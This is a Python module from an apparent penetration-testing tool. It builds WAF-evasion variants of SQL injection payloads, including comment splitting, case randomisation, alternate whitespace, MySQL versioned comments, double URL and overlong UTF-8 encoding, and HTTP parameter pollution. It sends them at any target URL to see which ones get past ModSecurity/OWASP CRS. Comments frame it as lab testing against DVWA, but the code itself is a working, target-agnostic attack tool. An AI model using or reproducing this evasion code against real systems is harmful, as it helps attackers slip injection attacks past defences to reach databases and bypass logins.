"""
vuln/waf_evasion.py -- PHASE 4.5 (WAF Evasion)

WHY THIS EXISTS: Phase 3's WAF testing (ModSecurity + OWASP CRS,
documented in README) showed every textbook SQLi payload this tool
generates gets blocked -- CRS's libinjection rule (942100) and friends
catch payload SHAPE, not just keyword content. This module takes the
existing SQLI_BOOLEAN_PAIRS / SQLI_AUTH_BYPASS_PAYLOADS payload lists
from vuln_detector.py and generates obfuscated variants of each, then
re-sends them against the same target to see which variants change
the outcome.

WHAT "SUCCESS" MEANS HERE: ModSecurity's anomaly score is only visible
in the server-side audit log (SecAuditLog) -- not in the HTTP
response -- so this module can't read it over the network. What IS
observable remotely is the enforcement outcome: CRS in blocking mode
(SecRuleEngine On) returns HTTP 403 for anything that crosses the
anomaly-score threshold. So "blocked" here means "got a 403", and
"landed" means "did not get blocked". A landed payload still needs the
audit log (or DVWA's actual response) checked manually to confirm the
real anomaly score and rule out a false negative -- e.g. the WAF
passed it through AND the backend also didn't execute it. Same
"flag it, don't fake it" pattern as Phase 3.5's crawler limitations --
not glossed over.

Three obfuscation techniques, generated PER-TECHNIQUE (never combined/
stacked) so a result points to exactly which single technique changed
the outcome, not an opaque "obfuscated payload" blob:

  1. comment_splitting     -- inline /**/  right after SQL keywords,
                               splitting tokens libinjection's
                               tokenizer expects adjacent
                               (e.g. "OR" -> "OR/**/")
  2. case_randomization     -- mixed-case keywords (oR, Or) -- expected
                               to be the WEAKEST technique since
                               CRS/libinjection normalize case before
                               matching; included anyway because a
                               negative result here is itself evidence
                               that CRS really does case-normalize as
                               documented, not just assumed
  3. whitespace_alternation -- replaces literal spaces with SQL-legal
                               alternates (/**/  tab, newline) -- three
                               separate technique entries, not one
                               lumped "whitespace" label, so results
                               distinguish which alternate mattered
"""

import json
import os
import re
import random
import time
import requests

from phantomstrike.core.config import OUTPUT_DIR, HTTP_REQUEST_TIMEOUT
from phantomstrike.utils import logger
from phantomstrike.vuln.vuln_detector import SQLI_BOOLEAN_PAIRS, SQLI_AUTH_BYPASS_PAYLOADS


# --- obfuscation transforms -------------------------------------------

# Deliberately small and specific to the payloads actually in use above --
# not a general-purpose SQL tokenizer.
_SQLI_KEYWORDS = ["OR", "AND", "SELECT"]


def comment_split(payload: str) -> str:
    """
    Inserts an inline SQL comment /**/  immediately after every
    whitespace-delimited keyword match (case-insensitive).
    e.g. "1' OR '1'='1" -> "1' OR/**/'1'='1"
    """
    def repl(match):
        return match.group(0) + "/**/"

    pattern = r"\b(" + "|".join(_SQLI_KEYWORDS) + r")\b\s"
    return re.sub(pattern, repl, payload, flags=re.IGNORECASE)


def randomize_case(payload: str) -> str:
    """
    Randomizes the case of every keyword occurrence.
    """
    def repl(match):
        word = match.group(0)
        return "".join(
            c.upper() if random.random() < 0.5 else c.lower()
            for c in word
        )

    pattern = r"\b(" + "|".join(_SQLI_KEYWORDS) + r")\b"
    return re.sub(pattern, repl, payload, flags=re.IGNORECASE)


def alternate_whitespace(payload: str, replacement: str) -> str:
    """
    Replaces literal space characters with a SQL-legal alternate.
    replacement is a parameter rather than a fixed constant so one
    function covers all three whitespace variants below.
    """
    return payload.replace(" ", replacement)


# name -> replacement string. Each becomes its own technique entry in
# build_variants() below, not one merged "whitespace" bucket.
WHITESPACE_ALTERNATES = {
    "whitespace_inline_comment": "/**/",
    "whitespace_tab": "\t",
    "whitespace_newline": "\n",
    # Vertical tab (0x0B) -- distinct byte from a normal tab (0x09).
    # Grounded in a real CVE-tracked bypass (CVE-2020-22669 / CRS
    # GitHub issue #1727), which used \x0B as a SQL-legal whitespace
    # substitute to evade an older libinjection tokenizer. Expected
    # to be blocked here since CRS 3.3.9 (this lab's version) is well
    # past that fix -- testing anyway for a citable "confirmed
    # patched" data point rather than assuming.
    "whitespace_vertical_tab": "\x0b",
}


def mysql_versioned_comment(payload: str) -> str:
    """
    MySQL-specific "version comment" syntax: code inside /*! ... */
    executes normally on MySQL/MariaDB (optionally gated behind a
    version number, e.g. /*!50000OR*/ only runs on server version
    >= 5.00.00 -- omitting the number means "always run"). This is a
    genuinely different comment STYLE than the plain /**/ splitting
    already tested -- worth a separate data point on whether CRS's
    comment-detection rules key on the plain /**/ shape specifically
    or generalize to the /*!...*/ variant too.
    e.g. "1' OR '1'='1" -> "1'/*!50000OR*/'1'='1"
    """
    def repl(match):
        return f"/*!50000{match.group(0)}*/"

    pattern = r"\b(" + "|".join(_SQLI_KEYWORDS) + r")\b"
    return re.sub(pattern, repl, payload, flags=re.IGNORECASE)


def double_url_encode(payload: str) -> str:
    """
    Percent-encodes the payload TWICE, so the raw bytes on the wire
    look like %2527 for a single quote instead of %27. Exploits a
    potential decode-order mismatch: if the WAF inspects the request
    after only ONE decode pass, this payload is invisible to it at
    inspection time. Only becomes a real exploit if the backend app
    ALSO decodes twice (DVWA/PHP's $_GET does not, by default) --
    a "landed" result here is a WAF-layer finding, not automatically
    a confirmed full bypass. Must be sent via _send_raw(), not the
    normal requests params= path, or requests' own auto-encoding of
    '%' would corrupt the double-encoding.
    """
    once = "".join(f"%{ord(c):02X}" for c in payload)
    twice = once.replace("%", "%25")
    return twice


def overlong_utf8_quote(payload: str) -> str:
    """
    Replaces the literal single-quote (the actual injection breakout
    character in every payload here) with its invalid "overlong"
    2-byte UTF-8 encoding (%C0%A7) instead of the correct 1-byte ASCII
    form (%27). Some lenient parsers normalize this back to a real
    quote; strict UTF-8 validators reject it outright. CRS ships
    Unicode-normalization transformations specifically to catch this
    class of trick, so a block here is the EXPECTED result -- tested
    anyway to confirm this specific deployment enforces it rather than
    assuming. Also needs _send_raw() for the same reason as above.
    """
    return payload.replace("'", "%C0%A7")


def build_raw_encoded_variants(payload: str) -> list:
    """
    Techniques that must bypass requests' normal auto-encoding to work
    correctly -- kept in their own function/result bucket, tested via
    _send_raw() rather than _send(), same separation-of-concerns
    pattern as build_advanced_variants() vs build_variants().
    """
    return [
        ("double_url_encoding", double_url_encode(payload)),
        ("overlong_utf8_quote", overlong_utf8_quote(payload)),
    ]


def build_advanced_variants(payload: str) -> list:
    """
    Second-tier techniques, kept separate from build_variants() above
    since they're a different class of trick (MySQL-dialect-specific
    syntax) rather than generic string obfuscation -- keeping them in
    their own function/result bucket means a "blocked 47/48" summary
    from round 1 isn't silently diluted by round 2's results, and vice
    versa.
    """
    return [
        ("mysql_versioned_comment", mysql_versioned_comment(payload)),
    ]


def build_variants(payload: str) -> list:
    """
    Returns [(technique_name, variant_payload), ...] for one base
    payload -- the full obfuscated set tested per payload, one
    technique at a time.
    """
    variants = [
        ("comment_splitting", comment_split(payload)),
        ("case_randomization", randomize_case(payload)),
    ]
    for name, repl in WHITESPACE_ALTERNATES.items():
        variants.append((name, alternate_whitespace(payload, repl)))
    return variants


# --- tester -------------------------------------------------------------

class WAFEvasionTester:
    """
    Re-sends the existing SQLi payload lists (and their obfuscated
    variants) against a single target endpoint/param, recording the
    remote-observable outcome (blocked=403 vs landed=anything else) for
    each. Scope for this phase: SQLi only, one endpoint/param per run --
    XSS/LFI evasion is backlog, same incremental-phase pattern as
    everything else in this project.
    """

    def __init__(self, target_url: str, param_name: str, session_cookie: str = None,
                 extra_params: dict = None, rate_limit_ms: int = 200):
        self.target_url = target_url
        self.param_name = param_name
        self.session_cookie = session_cookie
        self.extra_params = extra_params or {}
        self.rate_limit_ms = rate_limit_ms
        self.results = []

    def _send(self, payload: str):
        headers = {"Cookie": self.session_cookie} if self.session_cookie else None
        params = {self.param_name: payload, **self.extra_params}
        try:
            return requests.get(
                self.target_url, params=params, headers=headers,
                timeout=HTTP_REQUEST_TIMEOUT,
            )
        except requests.exceptions.RequestException as e:
            logger.warning(f"Request failed for payload {payload[:50]!r}: {e}")
            return None

    def _send_hpp(self, param_name: str, decoy_value: str, payload: str, payload_first: bool):
        """
        HTTP Parameter Pollution -- sends param_name TWICE in the same
        request (e.g. id=1&id=' OR 1=1--), rather than obfuscating the
        payload string itself. This is a structural technique, not a
        string one: some WAFs/backends inspect only the FIRST
        occurrence of a repeated param, while PHP's $_GET/$_POST uses
        the LAST occurrence of a duplicate key. If ModSecurity only
        evaluates the first occurrence and PHP executes the second,
        that's a real inspection/execution mismatch -- a different
        bypass class entirely from comment-splitting/case/whitespace.
        payload_first controls the order, since which position "wins"
        is itself an empirical question worth testing both ways rather
        than assuming.
        requests supports a list value for one param key to send it
        multiple times -- params={"id": ["1", payload]} sends
        id=1&id=<payload> in that order.
        """
        headers = {"Cookie": self.session_cookie} if self.session_cookie else None
        values = [payload, decoy_value] if payload_first else [decoy_value, payload]
        params = {self.param_name: values, **self.extra_params}
        try:
            return requests.get(
                self.target_url, params=params, headers=headers,
                timeout=HTTP_REQUEST_TIMEOUT,
            )
        except requests.exceptions.RequestException as e:
            logger.warning(f"HPP request failed for payload {payload[:50]!r}: {e}")
            return None

    def _record_result(self, source: str, technique: str, payload: str, resp) -> dict:
        """
        Shared outcome-classification logic, extracted so both the
        normal _send() path (_test_one, below) and the HPP path
        (_send_hpp, above) produce identically-shaped, identically-
        classified result dicts instead of duplicating the
        no_response/waf_blocked/backend_error/landed logic twice.
        """
        status = resp.status_code if resp is not None else None

        if status is None:
            outcome = "no_response"
        elif status == 403:
            outcome = "waf_blocked"
        elif status >= 500:
            outcome = "backend_error"
        else:
            outcome = "landed"

        result = {
            "source": source,
            "technique": technique,
            "payload": payload,
            "status_code": status,
            "outcome": outcome,
        }
        self.results.append(result)
        logger.info(f"[{technique}] {outcome.upper()} (HTTP {status}) -- {payload[:60]!r}")
        return result

    def _send_raw(self, param_name: str, raw_encoded_value: str):
        """
        Sends raw_encoded_value for param_name WITHOUT letting requests
        auto-encode it again. Needed for double_url_encode() and
        overlong_utf8_quote() above, where the exact percent-encoded
        bytes on the wire ARE the technique -- going through requests'
        normal params= dict would re-encode any literal '%' as '%25',
        turning a deliberate '%2527' into '%252527' and breaking the
        whole point. Query string built by hand instead.
        """
        headers = {"Cookie": self.session_cookie} if self.session_cookie else None
        query = f"{param_name}={raw_encoded_value}"
        for k, v in self.extra_params.items():
            query += f"&{k}={v}"
        url = f"{self.target_url}?{query}"
        try:
            return requests.get(url, headers=headers, timeout=HTTP_REQUEST_TIMEOUT)
        except requests.exceptions.RequestException as e:
            logger.warning(f"Raw-encoded request failed for {raw_encoded_value[:50]!r}: {e}")
            return None

    def _test_one(self, source: str, technique: str, payload: str) -> dict:
        if self.rate_limit_ms > 0:
            time.sleep(self.rate_limit_ms / 1000.0)

        resp = self._send(payload)
        status = resp.status_code if resp is not None else None

        # 4-way classification, not a binary blocked/not-blocked --
        # a bare HTTP 500 means the WAF let the payload through but
        # something broke downstream (backend error, not necessarily
        # a working attack). That's a genuinely different, WEAKER
        # signal than a clean 200 -- conflating the two would count
        # "we broke the backend" as "we landed a bypass", exactly the
        # kind of false-positive this project exists to avoid.
        return self._record_result(source, technique, payload, resp)

    def run(self) -> list:
        logger.info(f"Starting WAF evasion test against {self.target_url} (param={self.param_name})")

        # SQLI_BOOLEAN_PAIRS is (true, false) tuples -- only the TRUE
        # half is an "attack" worth evading; FALSE is just the control
        # used elsewhere for boolean_diff.
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            self._test_one("boolean_pair", "baseline", true_payload)
            for technique, variant in build_variants(true_payload):
                self._test_one("boolean_pair", technique, variant)

        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            self._test_one("auth_bypass", "baseline", payload)
            for technique, variant in build_variants(payload):
                self._test_one("auth_bypass", technique, variant)

        # Round 2 -- advanced techniques (MySQL versioned comments),
        # same payload sources, kept in the same self.results list but
        # tagged with distinct technique names so they're identifiable
        # in the saved JSON without a second file.
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            for technique, variant in build_advanced_variants(true_payload):
                self._test_one("boolean_pair", technique, variant)
        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            for technique, variant in build_advanced_variants(payload):
                self._test_one("auth_bypass", technique, variant)

        # HTTP Parameter Pollution -- structural technique, tested
        # against the TRUE half of each boolean pair and each
        # auth-bypass payload, both value orders. Decoy value "1" is a
        # simple non-attack baseline for the duplicate slot.
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            for payload_first, technique in ((False, "hpp_decoy_first"), (True, "hpp_payload_first")):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_hpp(self.param_name, "1", true_payload, payload_first)
                self._record_result("boolean_pair", technique, true_payload, resp)
        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            for payload_first, technique in ((False, "hpp_decoy_first"), (True, "hpp_payload_first")):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_hpp(self.param_name, "1", payload, payload_first)
                self._record_result("auth_bypass", technique, payload, resp)

        # Round 3 -- encoding-layer techniques. Sent via _send_raw()
        # (not _send()) since these rely on exact raw wire bytes that
        # requests' normal encoding would corrupt. Technique name
        # "double_url_encoding" landing here needs the caveat carried
        # into the summary/README write-up: it shows a WAF-layer gap,
        # not automatically a confirmed full exploit (see docstring).
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            for technique, raw_value in build_raw_encoded_variants(true_payload):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_raw(self.param_name, raw_value)
                self._record_result("boolean_pair", technique, true_payload, resp)
        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            for technique, raw_value in build_raw_encoded_variants(payload):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_raw(self.param_name, raw_value)
                self._record_result("auth_bypass", technique, payload, resp)

        out_path = self._save_results()
        landed = [r for r in self.results if r["outcome"] == "landed"]
        backend_errors = [r for r in self.results if r["outcome"] == "backend_error"]
        logger.success(
            f"WAF evasion test complete -- {len(landed)}/{len(self.results)} "
            f"payload(s) landed (clean non-403 response), "
            f"{len(backend_errors)} backend_error (WAF passed it, response was 5xx -- "
            f"inconclusive, needs manual check), saved to {out_path}. "
            f"Manually check the ModSecurity audit log / actual DVWA "
            f"response for each 'landed' result before calling it a real bypass."
        )
        return self.results

    def _save_results(self) -> str:
        os.makedirs(OUTPUT_DIR, exist_ok=True)
        safe_name = self.target_url.replace("://", "_").replace("/", "_")
        out_path = os.path.join(OUTPUT_DIR, f"waf_evasion_{safe_name}_{self.param_name}.json")
        with open(out_path, "w") as f:
            json.dump(self.results, f, indent=2)
        return out_path
